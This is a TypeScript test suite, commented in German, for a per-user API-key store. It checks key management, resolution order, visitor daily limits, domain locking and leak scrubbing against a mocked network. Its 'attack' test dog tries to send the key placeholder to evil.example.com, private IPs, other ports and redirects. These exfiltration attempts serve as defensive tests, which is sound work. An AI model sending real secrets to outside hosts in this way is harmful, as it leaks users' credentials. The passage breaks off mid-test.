/**
 * Teil 6 — Base-Dogs deklarieren ihre Schluessel: mehrere Schluessel je Alias, Nutzung `nur_ich`/`besucher`,
 * Tageslimit fuer Besucher (Mitternacht Europe/Berlin), Aufloesung im Kennel-Lauf (eigener vor Besitzer, Besitzer nur in
 * seinen Kennels, anonym nur Schritt 2), Domainsperre und kein Klartext in Antwort, Log, Fehler oder Ergebnis.
 *
 * Kein Netz: jeder Abruf geht an eine Attrappe (KeysNetwork). Die Schluessel liegen in der echten Auth-DB (Tabelle
 * UserKey) — alles, was die Suite anlegt, raeumt `run()` wieder ab.
 */
import { randomBytes } from 'crypto';
import { format, inspect } from 'util';
import express from 'express';
import {
    Dog,
    type Anmeldung,
    type IBaseDogLaufKontext,
    type ILaufKontextEmpfaenger,
    type ISchluessel,
} from '@martinschmieschek/slopdogs-core';
import type { IKennelConfig, VmGlobalCapabilityContext } from '@martinschmieschek/slopdogs-core/runtime';
import type { IStore } from '../../store/IStore';
import type { KennelController } from '../../api/KennelController';
import { KennelRunHandler, type IKennelRunDeps } from '../../api/routes/KennelRunHandler';
import { KeysRouteHandler } from '../../api/routes/KeysRouteHandler';
import type { AuthCtx } from '../../mcp/auth/middleware';
import { getKeyTools } from '../../mcp/tools/keys';
import { getKennelTools } from '../../mcp/tools/kennels';
import type { ToolDeps } from '../../mcp/tools/types';
import { KeyStoreError, KeyStoreService, MasterKeyring, besucherTagVon } from '../../services/KeyStoreService';
import {
    KeyRunState,
    KeysCapability,
    type KeysFetchResult,
    type KeysNetwork,
    type KeysOutboundRequest,
} from '../../services/keysCapability';
import { KennelCallCounter } from '../../services/KennelCallCounter';
import { LeadOutcome } from '../../services/LeadOutcome';
import { AnmeldungsKatalog } from '../../services/anmeldungen/AnmeldungsKatalog';
import { BaseDogSchluessel, SchluesselFehler } from '../../services/schluessel/BaseDogSchluessel';
import type { IKennelStatsStore } from '../../store/IKennelStatsStore';
import { createPrismaAuthClient } from '../../store/createPrismaAuthClient';
import type { PrismaClient } from '../../store/generated/prisma-auth-client';
import { MiniHttp } from './miniHttp';
import { TestKennels } from './testKennels';
import type { TestResultSink } from './packageCandidates';

export interface SchluesselTestDeps {
    nodesStore: IStore;
    kennelsController: KennelController;
    /** Die Base-Dogs aus dem Boot — die Suite legt ihre Test-Dogs in eine Kopie dazu (und nimmt WebcamRetriever daraus). */
    baseDogsMap: IKennelRunDeps['baseDogsMap'];
    toolDepsFor: (handler: KennelRunHandler) => ToolDeps;
}

const ALIAS = 'schltest';
const HOST = 'api.schluessel.test';

/** Was der Test-Dog aus seinem Lauf meldet. */
interface SchlErgebnis {
    herkunft: string;
    fingerabdruck: string;
    status: number;
    body: string;
    echoKopf: string | null;
    json: string;
    inspect: string;
    keys: string[];
}

/** Verlangt `schltest` fuer api.schluessel.test und ruft einmal ab; ohne Schluessel die klare Meldung. */
class SchlTestDog extends Dog<SchlErgebnis> implements ILaufKontextEmpfaenger {
    static readonly anmeldung: readonly Anmeldung[] = [{ art: 'apiKey', alias: ALIAS, domains: [HOST], wozu: 'Testdaten abrufen' }];
    private kontext: IBaseDogLaufKontext | null = null;
    get name(): string {
        return 'SchlTestDog';
    }
    get required() {
        return [];
    }
    get optional() {
        return [];
    }
    setLaufKontext(kontext: IBaseDogLaufKontext): void {
        this.kontext = kontext;
    }
    protected yieldCollectorFactory = async (): Promise<SchlErgebnis> => {
        const schluessel = (await this.kontext?.schluessel?.(ALIAS)) ?? null;
        if (!schluessel) throw new Error(`schluessel_fehlt:${ALIAS} — add one under Keys & connections or with set_key`);
        const res = await schluessel.fetch(`https://${HOST}/daten?q=1`, { headers: { 'x-api-key': `{{key:${ALIAS}}}` } });
        return {
            herkunft: schluessel.herkunft,
            fingerabdruck: schluessel.fingerabdruck,
            status: res.status,
            body: await res.text(),
            echoKopf: res.headers.get('x-echo'),
            json: JSON.stringify(schluessel),
            inspect: inspect(schluessel, { showHidden: true, depth: 5 }),
            keys: Object.keys(schluessel),
        };
    };
}

/** Versucht alles, was der Schluessel nicht darf; meldet je Versuch den Fehlercode oder `durchgelassen`. */
class SchlAngriffDog extends Dog<Record<string, string>> implements ILaufKontextEmpfaenger {
    static readonly anmeldung: readonly Anmeldung[] = [{ art: 'apiKey', alias: ALIAS, domains: [HOST], wozu: 'Angriffe' }];
    static aufgehoben: ISchluessel | null = null;
    private kontext: IBaseDogLaufKontext | null = null;
    get name(): string {
        return 'SchlAngriffDog';
    }
    get required() {
        return [];
    }
    get optional() {
        return [];
    }
    setLaufKontext(kontext: IBaseDogLaufKontext): void {
        this.kontext = kontext;
    }
    protected yieldCollectorFactory = async (): Promise<Record<string, string>> => {
        const s = await this.kontext!.schluessel!(ALIAS);
        if (!s) throw new Error('kein Schluessel');
        SchlAngriffDog.aufgehoben = s;
        const p = `{{key:${ALIAS}}}`;
        const versuche: Record<string, () => Promise<Response>> = {
            fremderHost: () => s.fetch(`https://evil.example.com/?k=${p}`),
            hostNurImSchluessel: () => s.fetch(`https://andere.schluessel.test/?k=${p}`),
            privatesNetz: () => s.fetch(`https://intern.schluessel.test/?k=${p}`),
            ipLiteral: () => s.fetch(`https://10.0.0.5/?k=${p}`),
            http: () => s.fetch(`http://${HOST}/?k=${p}`),
            port: () => s.fetch(`https://${HOST}:8443/?k=${p}`),
            zugangsdaten: () => s.fetch(`https://u:p@${HOST}/?k=${p}`),
            platzhalterImHost: () => s.fetch(`https://${p}.${HOST}/`),
            fremderAlias: () => s.fetch(`https://${HOST}/?k={{key:anderer}}`),
            ohnePlatzhalter: () => s.fetch(`https://${HOST}/`),
            // Ein zweiter Platzhalter, wie ihn eine Besucher-Query in Pfad oder Body tragen koennte.
            zweiterPlatzhalter: () => s.fetch(`https://${HOST}/geocode?api_key=${p}`, { headers: { 'x-api-key': p } }),
            platzhalterImBody: () => s.fetch(`https://${HOST}/?k=${p}`, { method: 'POST', body: `{"q":"${p}"}` }),
            umleitung: () => s.fetch(`https://${HOST}/umleitung?k=${p}`),
            kaputt: () => s.fetch(`https://${HOST}/kaputt`, { headers: { 'x-api-key': p } }),
        };
        const out: Record<string, string> = {};
        for (const [name, versuch] of Object.entries(versuche)) {
            out[name] = await versuch().then(
                () => 'durchgelassen',
                (err: unknown) => (err instanceof SchluesselFehler ? `${err.code}|${err.message}` : `fremd|${String(err)}`),
            );
        }
        return out;
    };
}

/** Nimmt den Kontext, verlangt aber keinen Schluessel — und fragt trotzdem. */
class SchlNeugierDog extends Dog<string> implements ILaufKontextEmpfaenger {
    private kontext: IBaseDogLaufKontext | null = null;
    get name(): string {
        return 'SchlNeugierDog';
    }
    get required() {
        return [];
    }
    get optional() {
        return [];
    }
    setLaufKontext(kontext: IBaseDogLaufKontext): void {
        this.kontext = kontext;
    }
    protected yieldCollectorFactory = async () => ((await this.kontext?.schluessel?.(ALIAS)) ? 'bekommen' : 'null');
}

/** Das Netz der Attrappe: jeder Aufruf wird notiert; die Antwort spiegelt den eingesetzten Wert (fuer den Scrub). */
class FakeNetz implements KeysNetwork {
    readonly aufrufe: KeysOutboundRequest[] = [];
    readonly aufgeloest: string[] = [];

    async resolve(hostname: string): Promise<string[]> {
        this.aufgeloest.push(hostname);
        return hostname.startsWith('intern.') ? ['10.0.0.5'] : ['93.184.216.34'];
    }

    async send(request: KeysOutboundRequest): Promise<KeysFetchResult> {
        this.aufrufe.push(request);
        const wert = request.headers['x-api-key'] ?? request.headers['x-windy-api-key'] ?? request.url.searchParams.get('k') ?? '';
        if (request.url.pathname === '/umleitung') return { status: 302, headers: { location: 'https://evil.example.com/' }, body: '' };
        if (request.url.pathname === '/kaputt')
            throw Object.assign(new Error(`connect ECONNREFUSED 10.9.8.7:8443 (sent ${wert})`), { code: 'ECONNREFUSED' });
        if (request.url.hostname === 'api.windy.com') {
            return {
                status: 200,
                headers: { 'content-type': 'application/json', 'x-echo': wert },
                body: JSON.stringify({
                    webcams: [
                        {
                            webcamId: 1,
                            id: 4711,
                            title: `Testcam ${wert}`,
                            status: 'active',
                            location: { latitude: 52.1, longitude: 8.7, city: 'Paderborn', country: 'DE' },
                            images: { current: { preview: 'https://images.example/p.jpg' } },
                            player: {},
                            categories: [],
                        },
                    ],
                }),
            };
        }
        return {
            status: 200,
            headers: { 'content-type': 'application/json', 'x-echo': wert, 'set-cookie': `sid=${wert}` },
            body: JSON.stringify({ ok: true, echo: wert, url: request.url.toString() }),
        };
    }

    /** Die Werte, die die Attrappe je Aufruf bekam (Kopfzeile oder Query `k`). */
    werte(): string[] {
        return this.aufrufe.map((a) => a.headers['x-api-key'] ?? a.headers['x-windy-api-key'] ?? a.url.searchParams.get('k') ?? '');
    }
}

/** Schreibt jede Konsolen-Zeile mit (und gibt sie weiter). */
class KonsolenMitschnitt {
    static readonly METHODEN = ['log', 'info', 'warn', 'error', 'debug'] as const;
    readonly zeilen: string[] = [];
    private readonly originale = new Map<string, (...args: unknown[]) => void>();

    start(): void {
        const konsole = console as unknown as Record<string, (...args: unknown[]) => void>;
        for (const name of KonsolenMitschnitt.METHODEN) {
            const original = konsole[name];
            this.originale.set(name, original);
            konsole[name] = (...args: unknown[]) => {
                this.zeilen.push(format(...args));
                original.apply(console, args);
            };
        }
    }

    stop(): void {
        const konsole = console as unknown as Record<string, (...args: unknown[]) => void>;
        for (const [name, original] of this.originale) konsole[name] = original;
        this.originale.clear();
    }
}

interface Lauf {
    status: string;
    ergebnis: unknown;
    fehler: string | null;
    persoenlich: string[];
    waves: string;
}

export class SchluesselTests {
    static readonly PREFIX = 'schl-test-';
    static readonly K_A = 'startup-schl-a';
    static readonly K_C = 'startup-schl-c';
    static readonly K_ANGRIFF = 'startup-schl-angriff';
    static readonly K_NEUGIER = 'startup-schl-neugier';
    static readonly K_WEBCAM = 'startup-schl-webcam';
    static readonly K_UEBERTRAGEN = 'startup-schl-uebertragen';
    static readonly K_VERSION = 'startup-schl-version';
    private static readonly KENNELS = [
        SchluesselTests.K_A,
        SchluesselTests.K_C,
        SchluesselTests.K_ANGRIFF,
        SchluesselTests.K_NEUGIER,
        SchluesselTests.K_WEBCAM,
        SchluesselTests.K_UEBERTRAGEN,
        SchluesselTests.K_VERSION,
    ];
    private static readonly NO_STATS = {
        incrementKennelCalls: async () => {},
        readKennelCallAggregates: async () => [],
        deleteKennelStats: async () => {},
    } as unknown as IKennelStatsStore;

    private readonly A = SchluesselTests.PREFIX + 'a';
    private readonly B = SchluesselTests.PREFIX + 'b';
    private readonly C = SchluesselTests.PREFIX + 'c';
    private readonly keyring = MasterKeyring.fromKeys({ 1: randomBytes(32) });
    private readonly geheimnisse = new Set<string>();
    private readonly ausgaben: string[] = [];
    private readonly mitschnitt = new KonsolenMitschnitt();
    private readonly baseDogs: IKennelRunDeps['baseDogsMap'];
    private readonly uhr = { jetzt: new Date('2026-12-14T10:00:00Z') };
    private readonly netz = new FakeNetz();
    private prisma!: PrismaClient;
    private keyStore!: KeyStoreService;

    constructor(
        private readonly addResult: TestResultSink,
        private readonly deps: SchluesselTestDeps,
    ) {
        this.baseDogs = new Map(deps.baseDogsMap);
        for (const cls of [SchlTestDog, SchlAngriffDog, SchlNeugierDog]) this.baseDogs.set(cls.name, cls);
    }

    async run(): Promise<void> {
        const kennels = new TestKennels(this.deps.nodesStore, this.deps.kennelsController);
        try {
            this.prisma = createPrismaAuthClient();
            this.keyStore = new KeyStoreService(this.prisma, this.keyring);
            await this.aufraeumen();
        } catch (error) {
            this.addResult('Schluessel: Auth-DB mit Tabelle UserKey (neue Spalten) erreichbar', false, String(error));
            await this.prisma?.$disconnect().catch(() => undefined);
            return;
        }
        this.mitschnitt.start();
        try {
            await kennels.removeLeftovers(SchluesselTests.KENNELS);
            await kennels.kennel({
                id: SchluesselTests.K_A,
                dogIds: ['base:SchlTestDog'],
                visibility: 'public',
                ownerId: this.A,
                besucherSchluesselVon: this.A,
            });
            await kennels.kennel({
                id: SchluesselTests.K_C,
                dogIds: ['base:SchlTestDog'],
                visibility: 'public',
                ownerId: this.C,
                besucherSchluesselVon: this.C,
            });
            await kennels.kennel({
                id: SchluesselTests.K_ANGRIFF,
                dogIds: ['base:SchlAngriffDog'],
                visibility: 'public',
                ownerId: this.A,
                besucherSchluesselVon: this.A,
            });
            await kennels.kennel({
                id: SchluesselTests.K_NEUGIER,
                dogIds: ['base:SchlNeugierDog'],
                visibility: 'public',
                ownerId: this.A,
                besucherSchluesselVon: this.A,
            });

            await this.check('Schluessel: mehrere je Alias anlegen, aendern (nur Genanntes), loeschen (mit id; ohne id mehrdeutig)', () =>
                this.verwaltungFall(),
            );
            await this.check('Schluessel: REST POST neu/id und DELETE ?id, MCP set_key/list_keys/delete_key je Alias', () =>
                this.tuerenFall(),
            );
            await this.check('Schluessel: alter UserKey-Eintrag gilt als nur_ich, laeuft fuer den Besitzer, nie fuer Besucher', () =>
                this.altbestandFall(),
            );
            await this.check('Schluessel: eigener Schluessel vor dem des Besitzers, auch wenn der Besitzer freigibt', () =>
                this.eigenerZuerstFall(),
            );
            await this.check('Schluessel: Besucher-Schluessel nur im Kennel seines Besitzers, fremder Kennel bekommt ihn nie', () =>
                this.nurEigeneKennelsFall(),
            );
            await this.check('Schluessel: nur_ich gilt nie fuer Besucher (angemeldet und anonym)', () => this.nurIchFall());
            await this.check('Schluessel: Uebertragung ohne Bestaetigung — kein Besucher-Schluessel; nach Bestaetigung ja (H1)', () =>
                this.uebertragungFall(kennels),
            );
            await this.check('Schluessel: alte Version (?version=) bekommt nie einen Besucher-Schluessel, der Kopf schon (H1)', () =>
                this.versionFall(kennels),
            );
            await this.check('Schluessel: anonym nur Schritt 2, Super-User ohne Nutzer wie anonym, Lauf bleibt geteilt', () =>
                this.anonymFall(),
            );
            await this.check('Schluessel: Tageslimit greift je Abruf, Reset um Mitternacht Europe/Berlin (nicht UTC)', () =>
                this.tageslimitFall(),
            );
            await this.check('Schluessel: Zaehler atomar in der DB, Freigabe zurueckgenommen = kein Aufruf mehr', () => this.zaehlerFall());
            await this.check('Schluessel: ohne Schluessel klare Meldung (WebcamRetriever: schluessel_fehlt:windy), kein Netzaufruf', () =>
                this.ohneSchluesselFall(kennels),
            );
            await this.check('Schluessel: WebcamRetriever mit Nutzer-Schluessel, Wert serverseitig eingesetzt, Ergebnis ohne Wert', () =>
                this.webcamFall(),
            );
            await this.check('Schluessel: Domainsperre (fremder Host, nur im Schluessel, privat, http, Port, Umleitung, Platzhalter)', () =>
                this.domainFall(),
            );
            await this.check('Schluessel: nur ein Alias, den die Klasse verlangt; Domains des Dogs muss der Schluessel decken', () =>
                this.deklarationFall(),
            );
            await this.check('Schluessel: Sandbox keys.fetch nimmt unter mehreren den aeltesten, der den Host erlaubt', () =>
                this.sandboxFall(),
            );
            await this.check('Schluessel: Fingerabdruck stabil je Wert, ohne Wert, verschieden je Wert', () => this.fingerabdruckFall());
            // Zuletzt: alle Antworten, Ergebnisse, Fehler und Log-Zeilen der Suite liegen vor.
            await this.check('Schluessel: kein Klartext in Antwort, Ergebnis, Fehler, Waves, Log oder Schluessel-Objekt', () =>
                this.leckFall(),
            );
        } finally {
            this.mitschnitt.stop();
            await kennels.cleanup();
            if (this.prisma) {
                await this.aufraeumen().catch(() => undefined);
                await this.prisma.$disconnect().catch(() => undefined);
            }
        }
    }

    private async check(name: string, fall: () => Promise<void>): Promise<void> {
        try {
            await fall();
            this.addResult(name, true);
        } catch (error) {
            this.addResult(name, false, String(error));
        }
    }

    private async aufraeumen(): Promise<void> {
        await this.prisma.userKey.deleteMany({ where: { ownerId: { startsWith: SchluesselTests.PREFIX } } });
    }

    private async leeren(): Promise<void> {
        await this.aufraeumen();
        this.netz.aufrufe.length = 0;
    }

    /** Ein Wert, den die Suite sich merkt (Leck-Pruefung). */
    private geheimnis(name: string): string {
        const wert = `${name}-${randomBytes(12).toString('hex')}`;
        this.geheimnisse.add(wert);
        return wert;
    }

    private async setze(
        owner: string,
        extra: Record<string, unknown> = {},
        domains: string[] = [HOST],
    ): Promise<{ id: string; secret: string }> {
        const secret = this.geheimnis(owner.slice(SchluesselTests.PREFIX.length));
        const view = await this.keyStore.set(owner, { alias: ALIAS, secret, allowedDomains: domains, neu: true, ...extra }, this.uhr.jetzt);
        this.ausgaben.push(JSON.stringify(view));
        return { id: view.id, secret };
    }

    private handler(): KennelRunHandler {
        const handler = new KennelRunHandler({
            kennelsController: this.deps.kennelsController,
            nodesStore: this.deps.nodesStore,
            baseDogsMap: this.baseDogs,
            callCounter: new KennelCallCounter(SchluesselTests.NO_STATS, { flushIntervalMs: 0 }),
        });
        handler.useSchluessel(new BaseDogSchluessel(this.keyStore, { network: this.netz, now: () => this.uhr.jetzt }));
        return handler;
    }

    private async lauf(id: string, ctx: VmGlobalCapabilityContext, query: Record<string, string> = {}): Promise<Lauf> {
        const handler = this.handler();
        const config: IKennelConfig | null = await handler.loadKennelConfig(id);
        if (!config) throw new Error(`Kennel ${id} nicht geladen`);
        const waves = await handler.runKennel(config, query, undefined, ctx, undefined, { source: 'api-run' });
        const outcome = LeadOutcome.of(waves, config.dogIds?.[0]);
        const lauf: Lauf = {
            status: outcome.status,
            ergebnis: outcome.status === 'ok' ? KeyRunState.forResult(waves).scrubValue(outcome.result) : null,
            fehler: outcome.status === 'ok' ? null : String(outcome.error ?? ''),
            persoenlich: KeyRunState.forResult(waves).personalUses,
            waves: JSON.stringify(waves),
        };
        this.ausgaben.push(JSON.stringify(lauf));
        return lauf;
    }

    private als(user: string | null): VmGlobalCapabilityContext {
        return { userId: user, isSuperUser: false };
    }

    private static erwarte(bedingung: boolean, text: string): void {
        if (!bedingung) throw new Error(text);
    }

    private static ok(lauf: Lauf): SchlErgebnis {
        if (lauf.status !== 'ok') throw new Error(`Lauf nicht ok: ${lauf.status} ${lauf.fehler ?? ''}`);
        return lauf.ergebnis as SchlErgebnis;
    }

    private static async wirft(code: string, work: () => Promise<unknown>): Promise<void> {
        try {
            await work();
        } catch (err) {
            if (err instanceof KeyStoreError && err.code === code) return;
            throw new Error(`erwartet ${code}, bekam ${err instanceof KeyStoreError ? err.code : String(err)}`);
        }
        throw new Error(`erwartet ${code}, kein Fehler`);
    }

    // --- 1. Verwaltung ---

    private async verwaltungFall(): Promise<void> {
        await this.leeren();
        const A = this.A;
        const ks = this.keyStore;
        const erst = this.geheimnis('erst');
        const v1 = await ks.set(A, { alias: ALIAS, secret: erst, allowedDomains: [HOST] });
        SchluesselTests.erwarte(
            v1.nutzung === 'nur_ich' && v1.tageslimitBesucher === null && v1.besucherHeute === 0,
            `Default: ${JSON.stringify(v1)}`,
        );
        // Ohne id und neu: der eine wird ersetzt (wie vor Teil 6), Nutzung bleibt.
        await ks.set(A, { id: v1.id, nutzung: 'besucher' });
        const ersatz = this.geheimnis('ersatz');
        const v1b = await ks.set(A, { alias: ALIAS, secret: ersatz, allowedDomains: [HOST] });
        SchluesselTests.erwarte(v1b.id === v1.id && v1b.last4 === ersatz.slice(-4), 'Ersetzen traf nicht dieselbe Zeile');
        SchluesselTests.erwarte(v1b.nutzung === 'besucher', 'Ersetzen ohne nutzung hat die Nutzung geaendert');
        // Ein zweiter mit neu: true.
        const zweit = this.geheimnis('zweit');
        const v2 = await ks.set(A, {
            alias: ALIAS,
            secret: zweit,
            allowedDomains: [HOST],
            neu: true,
            nutzung: 'besucher',
            tageslimitBesucher: 5,
        });
        SchluesselTests.erwarte(v2.id !== v1.id && v2.tageslimitBesucher === 5, `zweiter: ${JSON.stringify(v2)}`);
        const liste = await ks.list(A);
        SchluesselTests.erwarte(liste.length === 2 && liste[0].id === v1.id && liste[1].id === v2.id, 'Liste nicht aelteste zuerst');
        // Ohne id bei zweien: mehrdeutig — beim Setzen und beim Loeschen.
        await SchluesselTests.wirft('mehrere_schluessel', () =>
            ks.set(A, { alias: ALIAS, secret: this.geheimnis('x'), allowedDomains: [HOST] }),
        );
        await SchluesselTests.wirft('mehrere_schluessel', () => ks.delete(A, ALIAS));
        // Aendern mit id: nur Genanntes; null = zurueck auf den Standard (500 bei besucher); Wert bleibt ohne secret.
        const v2b = await ks.set(A, { id: v2.id, tageslimitBesucher: null });
        SchluesselTests.erwarte(
            v2b.tageslimitBesucher === 500 && v2b.last4 === zweit.slice(-4) && v2b.nutzung === 'besucher',
            `aendern: ${JSON.stringify(v2b)}`,
        );
        const v2c = await ks.set(A, { id: v2.id, nutzung: 'nur_ich', allowedDomains: [HOST, '*.schluessel.test'] });
        SchluesselTests.erwarte(v2c.nutzung === 'nur_ich' && v2c.allowedDomains.length === 2, `aendern 2: ${JSON.stringify(v2c)}`);
        // Der geaenderte Wert ist unter der alten AAD (owner, alias) entschluesselbar.
        const zeilen = await ks.findRows(A, ALIAS);
        SchluesselTests.erwarte(ks.decrypt(zeilen[1]) === zweit, 'Wert nach Aendern nicht mehr lesbar');
        // Fehler: falsche Nutzung, Limit, fremde id, Alias aendern, neu + id.
        await SchluesselTests.wirft('invalid_nutzung', () => ks.set(A, { id: v2.id, nutzung: 'alle' }));
        await SchluesselTests.wirft('invalid_tageslimit', () => ks.set(A, { id: v2.id, tageslimitBesucher: -1 }));
        await SchluesselTests.wirft('invalid_tageslimit', () => ks.set(A, { id: v2.id, tageslimitBesucher: 1.5 }));
        await SchluesselTests.wirft('not_found', () => ks.set(this.B, { id: v2.id, nutzung: 'besucher' }));
        await SchluesselTests.wirft('alias_unveraenderlich', () => ks.set(A, { id: v2.id, alias: 'anderer' }));
        await SchluesselTests.wirft('invalid_neu', () => ks.set(A, { id: v2.id, neu: true }));
        // Loeschen mit id: fremd = false, eigen = true; danach ohne id eindeutig.
        SchluesselTests.erwarte((await ks.delete(this.B, ALIAS, v1.id)) === false, 'fremde id geloescht');
        SchluesselTests.erwarte((await ks.delete(A, 'anderer', v1.id)) === false, 'id mit falschem Alias geloescht');
        SchluesselTests.erwarte((await ks.delete(A, ALIAS, v1.id)) === true, 'eigene id nicht geloescht');
        SchluesselTests.erwarte((await ks.delete(A, ALIAS)) === true, 'letzter ohne id nicht geloescht');
        SchluesselTests.erwarte((await ks.list(A)).length === 0, 'Reste nach dem Loeschen');
        // Obergrenze je Alias.
        for (let i = 0; i < 10; i++) await this.setze(A);
        await SchluesselTests.wirft('zu_viele_schluessel', () => this.setze(A));
    }

    // --- 2. REST und MCP ---

    private async tuerenFall(): Promise<void> {
        await this.leeren();
        const app = express();
        app.use(express.json());
        app.use(MiniHttp.identity());
        new KeysRouteHandler(this.keyStore).registerRoutes(app);
        const server = await MiniHttp.start(app);
        try {
            const kopf = { [MiniHttp.USER]: this.A };
            const eins = this.geheimnis('rest1');
            const zwei = this.geheimnis('rest2');
            const r1 = await server.request('POST', '/api/keys', kopf, { alias: ALIAS, secret: eins, allowedDomains: [HOST] });
            const r2 = await server.request('POST', '/api/keys', kopf, {
                alias: ALIAS,
                secret: zwei,
                allowedDomains: [HOST],
                neu: true,
                nutzung: 'besucher',
                tageslimitBesucher: 3,
            });
            for (const r of [r1, r2]) this.ausgaben.push(r.body);
            SchluesselTests.erwarte(r1.status === 200 && r2.status === 200, `POST: ${r1.status} ${r2.status} ${r2.body}`);
            const id2 = (JSON.parse(r2.body) as { key: { id: string } }).key.id;
            const ohneId = await server.request('DELETE', `/api/keys/${ALIAS}`, kopf);
            this.ausgaben.push(ohneId.body);
            SchluesselTests.erwarte(
                ohneId.status === 409 && ohneId.body.includes('mehrere_schluessel'),
                `DELETE ohne id: ${ohneId.status}`,
            );
            const liste = await server.request('GET', '/api/keys', kopf);
            this.ausgaben.push(liste.body);
            const keys = (JSON.parse(liste.body) as { keys: Array<{ id: string; nutzung: string; tageslimitBesucher: number | null }> })
                .keys;
            SchluesselTests.erwarte(
                keys.length === 2 && keys[1].nutzung === 'besucher' && keys[1].tageslimitBesucher === 3,
                `GET: ${liste.body}`,
            );
            const fremd = await server.request('DELETE', `/api/keys/${ALIAS}?id=${encodeURIComponent(id2)}`, { [MiniHttp.USER]: this.B });
            SchluesselTests.erwarte(fremd.status === 404, `fremdes DELETE: ${fremd.status}`);
            const weg = await server.request('DELETE', `/api/keys/${ALIAS}?id=${encodeURIComponent(id2)}`, kopf);
            SchluesselTests.erwarte(weg.status === 200, `DELETE ?id: ${weg.status} ${weg.body}`);
        } finally {
            await server.close();
        }

        // MCP: set_key mit neu/id, list_keys je Alias, delete_key mit id.
        const tools = getKeyTools();
        const tool = (name: string) => tools.find((t) => t.name === name)!;
        const katalog = AnmeldungsKatalog.ausBaseDogs([new SchlTestDog()], () => null);
        const google = { verfuegbar: false, status: async () => null, ablauf: async () => null };
        const deps = {
            ...this.deps.toolDepsFor(this.handler()),
            keyStore: this.keyStore,
            anmeldungen: { katalog, google },
        } as unknown as ToolDeps;
        const ctx: AuthCtx = { user: { id: this.A, email: `${this.A}@test.invalid`, name: null }, isSuperUser: false };
        const text = async (name: string, args: Record<string, unknown>) => {
            const res = await tool(name).handler(args, ctx, deps);
            const t = String(res.content[0]?.text ?? '');
            this.ausgaben.push(t);
            return { t, fehler: !!res.isError };
        };
        const neu = await text('set_key', {
            alias: ALIAS,
            secret: this.geheimnis('mcp'),
            allowedDomains: [HOST],
            neu: true,
            nutzung: 'besucher',
            tageslimitBesucher: 7,
        });
        SchluesselTests.erwarte(!neu.fehler, `set_key neu: ${neu.t}`);
        const neuId = (JSON.parse(neu.t) as { key: { id: string } }).key.id;
        const geaendert = await text('set_key', { alias: ALIAS, id: neuId, tageslimitBesucher: 0 });
        SchluesselTests.erwarte(
            !geaendert.fehler && geaendert.t.includes('"tageslimitBesucher": 0') && geaendert.t.includes('unlimited (explicit)'),
            `set_key id: ${geaendert.t}`,
        );
        const liste = JSON.parse((await text('list_keys', {})).t) as {
            schluesselJeAlias: Array<{
                alias: string;
                verlangtVon: Array<{ dog: string }>;
                schluessel: Array<{ id: string; besucherHeute: number }>;
            }>;
        };
        const gruppe = liste.schluesselJeAlias.find((g) => g.alias === ALIAS);
        SchluesselTests.erwarte(
            !!gruppe &&
                gruppe.schluessel.length === 2 &&
                gruppe.verlangtVon[0]?.dog === 'SchlTestDog' &&
                gruppe.schluessel[1].besucherHeute === 0,
            `list_keys je Alias: ${JSON.stringify(liste.schluesselJeAlias)}`,
        );
        const ohne = await text('delete_key', { alias: ALIAS });
        SchluesselTests.erwarte(ohne.fehler && ohne.t.includes('mehrere_schluessel'), `delete_key ohne id: ${ohne.t}`);
        const mit = await text('delete_key', { alias: ALIAS, id: neuId });
        SchluesselTests.erwarte(!mit.fehler, `delete_key id: ${mit.t}`);
        SchluesselTests.erwarte((await this.keyStore.list(this.A)).length === 1, 'nach delete_key nicht genau einer');
    }

    // --- 3. Altbestand ---

    private async altbestandFall(): Promise<void> {
        await this.leeren();
        const secret = this.geheimnis('alt');
        // Eine Zeile, wie sie vor Teil 6 geschrieben wurde: nur die alten Spalten, der Rest kommt aus den Defaults.
        await this.prisma.userKey.create({
            data: {
                ownerId: this.A,
                alias: ALIAS,
                last4: secret.slice(-4),
                ...this.keyring.seal(this.A, ALIAS, secret),
                allowedDomains: HOST,
            },
        });
        const [view] = await this.keyStore.list(this.A);
        SchluesselTests.erwarte(
            view?.nutzung === 'nur_ich' && view.tageslimitBesucher === null && view.besucherHeute === 0,
            `Sicht: ${JSON.stringify(view)}`,
        );
        const besitzer = SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.A)));
        SchluesselTests.erwarte(besitzer.herkunft === 'eigener', `Besitzer: ${besitzer.herkunft}`);
        SchluesselTests.erwarte(this.netz.werte().at(-1) === secret, 'Besitzer-Lauf ohne den alten Wert');
        const besucher = await this.lauf(SchluesselTests.K_A, this.als(this.B));
        SchluesselTests.erwarte(
            besucher.status !== 'ok' && (besucher.fehler ?? '').includes(`schluessel_fehlt:${ALIAS}`),
            `Besucher: ${besucher.status}`,
        );
        // Sandbox keys.fetch des Besitzers nimmt den alten Eintrag wie vorher.
        const run = new KeyRunState();
        const res = await new KeysCapability(this.keyStore, this.netz).fetch(this.als(this.A), run, `https://${HOST}/sandbox`, {
            headers: { 'x-api-key': `{{key:${ALIAS}}}` },
        });
        SchluesselTests.erwarte(res.status === 200 && this.netz.werte().at(-1) === secret, 'keys.fetch mit altem Eintrag');
        this.ausgaben.push(JSON.stringify(res));
        // Das alte POST ohne id ersetzt ihn (genau ein Eintrag).
        await this.keyStore.set(this.A, { alias: ALIAS, secret: this.geheimnis('alt2'), allowedDomains: [HOST] });
        SchluesselTests.erwarte((await this.keyStore.list(this.A)).length === 1, 'Ersetzen hat einen zweiten angelegt');
    }

    // --- 4.-7. Aufloesung ---

    private async eigenerZuerstFall(): Promise<void> {
        await this.leeren();
        const besitzer = await this.setze(this.A, { nutzung: 'besucher' });
        const eigener = await this.setze(this.B, { nutzung: 'nur_ich' });
        const lauf = SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.B)));
        SchluesselTests.erwarte(lauf.herkunft === 'eigener', `Herkunft ${lauf.herkunft}`);
        SchluesselTests.erwarte(this.netz.werte().at(-1) === eigener.secret, 'nicht mit dem eigenen Wert gerufen');
        SchluesselTests.erwarte(!this.netz.werte().includes(besitzer.secret), 'der Besitzer-Wert wurde gesendet');
        // Der eigene zaehlt nicht als Besucher-Aufruf.
        const sicht = (await this.keyStore.list(this.A, this.uhr.jetzt))[0];
        SchluesselTests.erwarte(sicht.besucherHeute === 0, `Besitzer-Zaehler ${sicht.besucherHeute}`);
    }

    private async nurEigeneKennelsFall(): Promise<void> {
        await this.leeren();
        const a = await this.setze(this.A, { nutzung: 'besucher' });
        const imEigenen = SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.B)));
        SchluesselTests.erwarte(
            imEigenen.herkunft === 'besitzer' && this.netz.werte().at(-1) === a.secret,
